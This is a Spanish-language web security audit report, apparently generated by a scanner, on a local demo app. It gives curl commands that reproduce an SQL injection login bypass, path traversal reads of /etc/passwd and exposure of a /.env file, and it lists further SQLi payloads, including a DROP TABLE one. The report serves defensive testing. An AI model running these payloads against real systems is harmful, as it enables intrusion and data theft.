# Reporte de auditoría de seguridad

| | |
|---|---|
| **Objetivo** | http://127.0.0.1:64276 |
| **Fecha** | 2026-12-22 10:19 |
| **Estado general** | 🔴 CRÍTICO |
| **Hallazgos** | 32 (9 critico, 15 alto, 6 medio, 2 bajo) |

## Hallazgos

| Severidad | Código | Categoría | Descripción |
|---|---|---|---|
| 🔴 CRITICO | AUTH-01 | Control de acceso | Responde sin autenticación: GET /auth/me → HTTP 200 |
| 🔴 CRITICO | AUTH-01 | Control de acceso | Responde sin autenticación: GET /users/ → HTTP 200 |
| 🔴 CRITICO | SQLI-03 | Inyección SQL | Login aceptado con payload de inyección: ' OR '1'='1 (línea base devolvía HTTP 401) |
| 🔴 CRITICO | CORS-02 | CORS | CORS refleja cualquier origen (https://atacante.ejemplo) con credenciales |
| 🔴 CRITICO | PATH-01 | Path traversal | Se leyó /etc/passwd con /../../../etc/passwd |
| 🔴 CRITICO | PATH-01 | Path traversal | Se leyó /etc/passwd con /..%2F..%2Fetc%2Fpasswd |
| 🔴 CRITICO | PATH-01 | Path traversal | Se leyó /etc/passwd con /%2e%2e/%2e%2e/etc/passwd |
| 🔴 CRITICO | PATH-01 | Path traversal | Se leyó /etc/passwd con /static/../../../etc/passwd |
| 🔴 CRITICO | FILE-01 | Información expuesta | Archivo sensible accesible públicamente: /.env |
| 🟠 ALTO | TLS-00 | TLS | El sitio no usa HTTPS |
| 🟠 ALTO | HDR-01 | Headers | Falta el header de seguridad Strict-Transport-Security |
| 🟠 ALTO | HDR-01 | Headers | Falta el header de seguridad Content-Security-Policy |
| 🟠 ALTO | RATE-01 | Rate limiting | 6 intentos de login fallidos seguidos sin bloqueo |
| 🟠 ALTO | XSS-01 | XSS | El parámetro 'q' refleja la entrada en el HTML sin escapar: <sec2864c34c95> |
| 🟠 ALTO | XSS-01 | XSS | El parámetro 'search' refleja la entrada en el HTML sin escapar: <sec2864c34c95> |
| 🟠 ALTO | XSS-01 | XSS | El parámetro 'query' refleja la entrada en el HTML sin escapar: <sec2864c34c95> |
| 🟠 ALTO | XSS-01 | XSS | El parámetro 's' refleja la entrada en el HTML sin escapar: <sec2864c34c95> |
| 🟠 ALTO | XSS-01 | XSS | El parámetro 'redirect' refleja la entrada en el HTML sin escapar: <sec2864c34c95> |
| 🟠 ALTO | XSS-01 | XSS | El parámetro 'next' refleja la entrada en el HTML sin escapar: <sec2864c34c95> |
| 🟠 ALTO | XSS-01 | XSS | El parámetro 'url' refleja la entrada en el HTML sin escapar: <sec2864c34c95> |
| 🟠 ALTO | XSS-01 | XSS | El parámetro 'callback' refleja la entrada en el HTML sin escapar: <sec2864c34c95> |
| 🟠 ALTO | XSS-01 | XSS | El parámetro 'return' refleja la entrada en el HTML sin escapar: <sec2864c34c95> |
| 🟠 ALTO | XSS-01 | XSS | El parámetro 'id' refleja la entrada en el HTML sin escapar: <sec2864c34c95> |
| 🟠 ALTO | XSS-01 | XSS | El parámetro 'name' refleja la entrada en el HTML sin escapar: <sec2864c34c95> |
| 🟡 MEDIO | HDR-01 | Headers | Falta el header de seguridad X-Content-Type-Options |
| 🟡 MEDIO | HDR-01 | Headers | Falta el header de seguridad X-Frame-Options |
| 🟡 MEDIO | HDR-01 | Headers | Falta el header de seguridad Referrer-Policy |
| 🟡 MEDIO | HDR-01 | Headers | Falta el header de seguridad Permissions-Policy |
| 🟡 MEDIO | DOCS-01 | Información expuesta | Documentación de la API accesible: /docs |
| 🟡 MEDIO | AUTH-02 | Autenticación | El login distingue usuarios reales de inexistentes (mensajes de error distintos) |
| 🔵 BAJO | HDR-02 | Headers | El header Server revela tecnología/versión: Werkzeug/2.0.1 Python/3.9.1 |
| 🔵 BAJO | HDR-04 | Headers | X-Powered-By expone: Express |

## Tecnologías detectadas

| Tecnología | Versión |
|---|---|
| Werkzeug | 2.0.1 |
| Express | _no visible_ |

## Evidencias / Prueba de concepto (reproducir manualmente)

> Cada hallazgo con evidencia trae el comando exacto para reproducirlo. Ejecútalo para confirmar el hallazgo antes de darlo por válido — ninguno modifica ni borra datos.

### [AUTH-01] Responde sin autenticación: GET /auth/me → HTTP 200

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/api/v1/auth/me'
```

Fragmento de la respuesta (HTTP 200):

```
[{"id": 1, "email": "demo@ejemplo.com"}]
```

### [AUTH-01] Responde sin autenticación: GET /users/ → HTTP 200

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/api/v1/users/'
```

Fragmento de la respuesta (HTTP 200):

```
[{"id": 1, "email": "demo@ejemplo.com"}]
```

### [SQLI-03] Login aceptado con payload de inyección: ' OR '1'='1 (línea base devolvía HTTP 401)

```bash
curl -s -i -X POST 'http://127.0.0.1:64276/api/v1/auth/login' -H 'Content-Type: application/json' -d '{"email": "' OR '1'='1", "password": "' OR '1'='1"}'
```

Fragmento de la respuesta (HTTP 200):

```
{"access_token": "falso"}
```

### [CORS-02] CORS refleja cualquier origen (https://atacante.ejemplo) con credenciales

```bash
curl -s -i -X OPTIONS 'http://127.0.0.1:64276/api/v1/auth/login' -H 'Origin: https://atacante.ejemplo' -H 'Access-Control-Request-Method: POST'
```

### [PATH-01] Se leyó /etc/passwd con /../../../etc/passwd

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/../../../etc/passwd'
```

Fragmento de la respuesta (HTTP 200):

```
root:x:0:0:root:/root:/bin/bash

```

### [PATH-01] Se leyó /etc/passwd con /..%2F..%2Fetc%2Fpasswd

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/..%2F..%2Fetc%2Fpasswd'
```

Fragmento de la respuesta (HTTP 200):

```
root:x:0:0:root:/root:/bin/bash

```

### [PATH-01] Se leyó /etc/passwd con /%2e%2e/%2e%2e/etc/passwd

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/%2e%2e/%2e%2e/etc/passwd'
```

Fragmento de la respuesta (HTTP 200):

```
root:x:0:0:root:/root:/bin/bash

```

### [PATH-01] Se leyó /etc/passwd con /static/../../../etc/passwd

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/static/../../../etc/passwd'
```

Fragmento de la respuesta (HTTP 200):

```
root:x:0:0:root:/root:/bin/bash

```

### [FILE-01] Archivo sensible accesible públicamente: /.env

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/.env'
```

Fragmento de la respuesta (HTTP 200):

```
SECRET_KEY=cambiame
DB_PASSWORD=postgres

```

### [XSS-01] El parámetro 'q' refleja la entrada en el HTML sin escapar: <sec2864c34c95>

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/?q=%3Csec2864c34c95%3E'
```

Fragmento de la respuesta (HTTP 200):

```
<h1>App demo</h1><div><sec2864c34c95></div>
```

### [XSS-01] El parámetro 'search' refleja la entrada en el HTML sin escapar: <sec2864c34c95>

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/?search=%3Csec2864c34c95%3E'
```

Fragmento de la respuesta (HTTP 200):

```
<h1>App demo</h1><div><sec2864c34c95></div>
```

### [XSS-01] El parámetro 'query' refleja la entrada en el HTML sin escapar: <sec2864c34c95>

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/?query=%3Csec2864c34c95%3E'
```

Fragmento de la respuesta (HTTP 200):

```
<h1>App demo</h1><div><sec2864c34c95></div>
```

### [XSS-01] El parámetro 's' refleja la entrada en el HTML sin escapar: <sec2864c34c95>

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/?s=%3Csec2864c34c95%3E'
```

Fragmento de la respuesta (HTTP 200):

```
<h1>App demo</h1><div><sec2864c34c95></div>
```

### [XSS-01] El parámetro 'redirect' refleja la entrada en el HTML sin escapar: <sec2864c34c95>

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/?redirect=%3Csec2864c34c95%3E'
```

Fragmento de la respuesta (HTTP 200):

```
<h1>App demo</h1><div><sec2864c34c95></div>
```

### [XSS-01] El parámetro 'next' refleja la entrada en el HTML sin escapar: <sec2864c34c95>

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/?next=%3Csec2864c34c95%3E'
```

Fragmento de la respuesta (HTTP 200):

```
<h1>App demo</h1><div><sec2864c34c95></div>
```

### [XSS-01] El parámetro 'url' refleja la entrada en el HTML sin escapar: <sec2864c34c95>

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/?url=%3Csec2864c34c95%3E'
```

Fragmento de la respuesta (HTTP 200):

```
<h1>App demo</h1><div><sec2864c34c95></div>
```

### [XSS-01] El parámetro 'callback' refleja la entrada en el HTML sin escapar: <sec2864c34c95>

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/?callback=%3Csec2864c34c95%3E'
```

Fragmento de la respuesta (HTTP 200):

```
<h1>App demo</h1><div><sec2864c34c95></div>
```

### [XSS-01] El parámetro 'return' refleja la entrada en el HTML sin escapar: <sec2864c34c95>

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/?return=%3Csec2864c34c95%3E'
```

Fragmento de la respuesta (HTTP 200):

```
<h1>App demo</h1><div><sec2864c34c95></div>
```

### [XSS-01] El parámetro 'id' refleja la entrada en el HTML sin escapar: <sec2864c34c95>

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/?id=%3Csec2864c34c95%3E'
```

Fragmento de la respuesta (HTTP 200):

```
<h1>App demo</h1><div><sec2864c34c95></div>
```

### [XSS-01] El parámetro 'name' refleja la entrada en el HTML sin escapar: <sec2864c34c95>

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/?name=%3Csec2864c34c95%3E'
```

Fragmento de la respuesta (HTTP 200):

```
<h1>App demo</h1><div><sec2864c34c95></div>
```

### [DOCS-01] Documentación de la API accesible: /docs

```bash
curl -s -i -X GET 'http://127.0.0.1:64276/docs'
```

Fragmento de la respuesta (HTTP 200):

```
<html>Swagger UI openapi</html>
```


## Recomendaciones

1. **[AUTH-01]** Exigir autenticación en el endpoint *(×2)*
2. **[SQLI-03]** Usar consultas parametrizadas y validar la entrada
3. **[CORS-02]** Usar una lista blanca explícita de orígenes
4. **[PATH-01]** Normalizar rutas y actualizar el servidor web *(×4)*
5. **[FILE-01]** Bloquear el acceso en el servidor web y rotar cualquier secreto expuesto
6. **[TLS-00]** Servir todo el tráfico por HTTPS y redirigir HTTP → HTTPS
7. **[HDR-01]** Agregar 'Strict-Transport-Security' en el servidor web o proxy inverso
8. **[HDR-01]** Agregar 'Content-Security-Policy' en el servidor web o proxy inverso
9. **[RATE-01]** Limitar intentos por IP/usuario (ej. 5/min) y bloquear con fail2ban
10. **[XSS-01]** Codificar la salida (HTML-encode) y aplicar una Content-Security-Policy estricta *(×11)*
11. **[HDR-01]** Agregar 'X-Content-Type-Options' en el servidor web o proxy inverso
12. **[HDR-01]** Agregar 'X-Frame-Options' en el servidor web o proxy inverso
13. **[HDR-01]** Agregar 'Referrer-Policy' en el servidor web o proxy inverso
14. **[HDR-01]** Agregar 'Permissions-Policy' en el servidor web o proxy inverso
15. **[DOCS-01]** Deshabilitarla en producción (FastAPI: docs_url=None, redoc_url=None)
16. **[AUTH-02]** Devolver siempre el mismo mensaje y tiempo de respuesta
17. **[HDR-02]** Ocultar la versión (nginx: server_tokens off)
18. **[HDR-04]** Eliminar el header X-Powered-By

## Datos técnicos

```json
{
  "tls": {},
  "headers": {
    "Strict-Transport-Security": null,
    "X-Content-Type-Options": null,
    "X-Frame-Options": null,
    "Content-Security-Policy": null,
    "Referrer-Policy": null,
    "Permissions-Policy": null,
    "Server": "Werkzeug/2.0.1 Python/3.9.1"
  },
  "control_acceso": {
    "/auth/me": 200,
    "/users/": 200,
    "/admin/": 404,
    "/settings/": 404
  },
  "rate_limit": {
    "codigos": [
      401,
      401,
      401,
      401,
      401,
      401
    ]
  },
  "sqli": [
    {
      "payload": "' OR '1'='1",
      "status": 200,
      "ms": 2
    },
    {
      "payload": "admin'--",
      "status": 401,
      "ms": 2
    },
    {
      "payload": "' UNION SELECT 1,2,3--",
      "status": 401,
      "ms": 2
    },
    {
      "payload": "1; DROP TABLE users--",
      "status": 401,
      "ms": 1
    },
    {
      "payload": "' OR 1=1#",
      "status": 401,
      "ms": 1
    },
    {
      "payload": "1' AND SLEEP(2)--",
      "status": 401,
      "ms": 1
    }
  ],
  "cors": {
    "allow_origin": "https://atacante.ejemplo",
    "allow_credentials": "true"
  },
  "path_traversal": [
    {
      "ruta": "/../../../etc/passwd",
      "status": 200
    },
    {
      "ruta": "/..%2F..%2Fetc%2Fpasswd",
      "status": 200
    },
    {
      "ruta": "/%2e%2e/%2e%2e/etc/passwd",
      "status": 200
    },
    {
      "ruta": "/static/../../../etc/passwd",
      "status": 200
    }
  ],
  "archivos_sensibles": {
    "/.env": 200,
    "/.git/config": 404,
    "/config.json": 404,
    "/.DS_Store": 404,
    "/backup.sql": 404
  },
  "docs_api": {
    "/docs": 200,
    "/redoc": 404,
    "/openapi.json": 404,
    "/api/docs": 404,
    "/api/v1/docs": 404,
    "/swagger": 404,
    "/swagger-ui": 404,
    "/swagger.json": 404
  },
  "enumeracion": {
    "misma_respuesta": false,
    "inexistente": 401,
    "existente": 401
  },
  "xss_reflejado": [
    {
      "param": "q",
      "reflejado_sin_escapar": true,
      "status": 200
    },
    {
      "param": "search",
      "reflejado_sin_escapar": true,
      "status": 200
    },
    {
      "param": "query",
      "reflejado_sin_escapar": true,
      "status": 200
    },
    {
      "param": "s",
      "reflejado_sin_escapar": true,
      "status": 200
    },
    {
      "param": "redirect",
      "reflejado_sin_escapar": true,
      "status": 200
    },
    {
      "param": "next",
      "reflejado_sin_escapar": true,
      "status": 200
    },
    {
      "param": "url",
      "reflejado_sin_escapar": true,
      "status": 200
    },
    {
      "param": "callback",
      "reflejado_sin_escapar": true,
      "status": 200
    },
    {
      "param": "return",
      "reflejado_sin_escapar": true,
      "status": 200
    },
    {
      "param": "id",
      "reflejado_sin_escapar": true,
      "status": 200
    },
    {
      "param": "name",
      "reflejado_sin_escapar": true,
      "status": 200
    }
  ],
  "tecnologias": {
    "Werkzeug": "2.0.1",
    "Express": ""
  },
  "carga": {
    "total": 20,
    "concurrencia": 5,
    "errores": 0,
    "limitados_429": 0,
    "promedio_ms": 2,
    "p95_ms": 4
  }
}
```

*Generado por [auditoria_web.py](https://github.com/Edwinbm/auditoria-seguridad-web) v1.2.0*
